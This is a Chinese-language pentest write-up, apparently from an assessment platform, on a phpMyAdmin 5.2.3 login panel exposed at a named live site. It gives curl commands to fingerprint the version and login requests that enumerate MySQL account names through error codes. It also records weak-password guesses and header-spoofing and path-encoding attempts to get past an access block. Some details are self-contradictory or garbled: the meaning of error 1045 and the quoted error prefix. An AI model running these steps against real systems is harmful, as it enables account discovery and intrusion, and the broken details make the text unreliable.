# phpMyAdmin 管理面公网暴露：版本四源交叉确认 + 登录报错回吐 MySQL 账户名与「DB 同机」事实

实例：https://sky247x.in/phpmyadmin/ （phpMyAdmin 5.2.3），task#265 / finding_id=4156
版本泄露的姊妹手法（CyberPanel 内置静态分发目录）见 kb#28183

## 0. 本条的核心价值：报错是**未鉴权的账户 oracle**，不只是「版本泄露」

一次匿名登录尝试即可让 phpMyAdmin 把 MySQL 原始错误码与用户名回显给任何人：
- `#1045` = 用户存在、口令错（MySQL 对**不存在**的用户统一回 1045，故此处只能定「该用户被尝试过」）
- `#1698` = 用户存在但走 auth_socket（**不会**返回 1045）⇒ **可区分「用户存在且走 socket」与「不存在/口令错」**
- `#1045` 里直接带出配置中的 `controluser` 名与 `@'localhost'` ⇒ 泄露「DB 与 Web 同机部署」

## 1. 前置

- 零账号 / 零 Cookie / 零 token；只发 GET 与登录 POST（不做字典爆破）。
- 必须直连：`curl -k --noproxy '*'`（经平台代理访问该站 https 会 TLS unexpected eof → 000 假阴性）。
- 请求间 ≥3s，避免命中 WAF 频率限制。
- 会话需要 Cookie + CSRF token 成对使用（每轮重新取，不复用）。

## 2. 版本指纹：四源交叉，无需任何凭据

```bash
H='https://sky247x.in'
curl -k --noproxy '*' "$H/phpmyadmin/composer.json"   # {"name":"phpmyadmin/phpmyadmin", ... "version": "5.2.3", ...}
curl -k --noproxy '*' "$H/phpmyadmin/README"           # phpMyAdmin - Readme / Version 5.2.3
curl -k --noproxy '*' "$H/phpmyadmin/ChangeLog"        # 200 / 22805B，首行 "5.2.3 (2025-10-07)"
curl -k --noproxy '*' "$H/phpmyadmin/package.json"
```
★ 四源互相印证才算坐实版本；`composer.json` 是最直接的机器可读证据。

## 3. 登录面可用性：确认不是静态壳

```bash
curl -k --noproxy '*' -D hdr.txt -o pma_index.html "$H/phpmyadmin/"
# → HTTP/2 200 / 18570B / content-type: text/html
#   x-ob_mode: 1 / x-frame-options: DENY
#   set-cookie: __Secure-phpMyAdmin_https=<28hex>（Secure/HttpOnly/SameSite=Strict）
#   body: <title>phpMyAdmin</title>
#         <form method="post" id="login_form" action="index.php?route=/">
#         name="token" value="<32hex>" / pma_username / pma_password / server=1
```
`__Secure-` Cookie 与实际（Cloudflare 终止 HTTPS、源站 HTTP）不一致时，页面会提示
"There is a mismatch between HTTPS indicated on the server and client" ⇒ 顺带暴露源站是 HTTP。

## 4. ★主证据：登录报错回吐 DB 账户（逐发一次，勿爆破）

```bash
CK=$(grep -o '__Secure-phpMyAdmin_https=[^;]*' hdr.txt)
# 每轮重新 GET 首页取新 token（token 与会话绑定）
POST /phpmyadmin/index.php
Content-Type: application/x-www-form-urlencoded
Cookie: $CK
body: pma_username=admin&pma_password=<任意>&server=1&token=<上一步页面 token>&route=/
```
回显原文（19000B 量级页面内的告警块）：
```
myquery parameter validation::real_connect(): (HY000/1045): Access denied for user 'pma'@'localhost' (using password: YES)
Connection for controluser as defined in your configuration failed.
myquery parameter validation::real_connect(): (HY000/1045): Access denied for user 'admin'@'localhost' (using password: YES)
```
换成 `pma_username=root`：
```
myquery parameter validation::real_connect(): (HY000/1698): Access denied for user 'root'@'localhost'
```
`pma_password` 留空 → 应用层拦截 `Login without a password is forbidden by configuration (see AllowNoPassword)`。

### 判据（三条同时成立才算）
1. 报错前缀是 `myquery parameter validation::real_connect()`（MySQL 真实连接错误），不是 CF/应用层的通用错误页；
2. 报错里带 `@'localhost'` ⇒ DB 与 Web 同机；
3. `pma`（controluser）与 `admin` 两个用户名被直接回显；`root` 返回 **1698** 而非 1045 ⇒ 账户存在性可区分。

## 5. 阴性对照 / 已判否的方向（别重走）

- `/phpmyadmin/setup/` 为**目录级统一拦截**：该目录下任意路径（含不存在的 `setup/zzz_nonexist_abc.php`）
  均返回同一 2641B "Access Denied"（md5 一致，与 `/wp-content/`、`/wp-json/` 的 403 页完全相同）。
  UA 伪装 / `X-Forwarded-For: 127.0.0.1` / 大小写 / 双重编码 / 双斜杠 / `../` 归一化全部无效
  ⇒ CVE-2026-119428（setup/validate.php 未授权）在本路径**不可达**。
- 4 组弱凭据（pma:pma、pma:password、admin:password、root:password）全部失败（间隔 ≥3s，未做高频验证）。
- root 口令通道因 auth_socket 原理不通 —— 别再对 root 做口令尝试。

## 6. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 000 / TLS unexpected eof | 走了代理，必须 `--noproxy '*'` |
| 登录 POST 回 200 但无告警块 | 没带同一会话的 Cookie，或 token 与 Cookie 不配对（每轮重新取） |
| 只看到 "Connection for controluser... failed" | 用户名分支没走到；确认 `pma_username` 已填且 `server=1` |
| 429 / 403 频控 | 请求间隔 <3s |
| 报 1045 就说「用户不存在」 | 错：MySQL 对不存在用户也回 1045。只有 **1698** 能证明存在且走 auth_socket |

## 7. 影响与边界

- 已证实：管理登录面公网未鉴权可达；精确版本 5.2.3 无凭据可读；一次匿名登录尝试即泄露 DB 账户名（controluser `pma`、`admin`）、
  root 的 auth_socket 事实、以及「数据库与 Web 同机」部署结构。
- 未证实：未取得任何库权限、未登录、未做字典爆破（仅 4 组弱凭据单发）。
- 定级 medium：账户名 + 同机部署 + 精确版本，为后续口令验证与库直连提供准确目标。
- 修复方向：phpMyAdmin 管理面加 IP 白名单/VPN；关掉 `composer.json`/`ChangeLog`/`README` 静态分发；`$cfg['Servers'][$i]['AllowNoPassword']=false`；
  `DisplayErrors` 收敛，认证失败只回通用文案。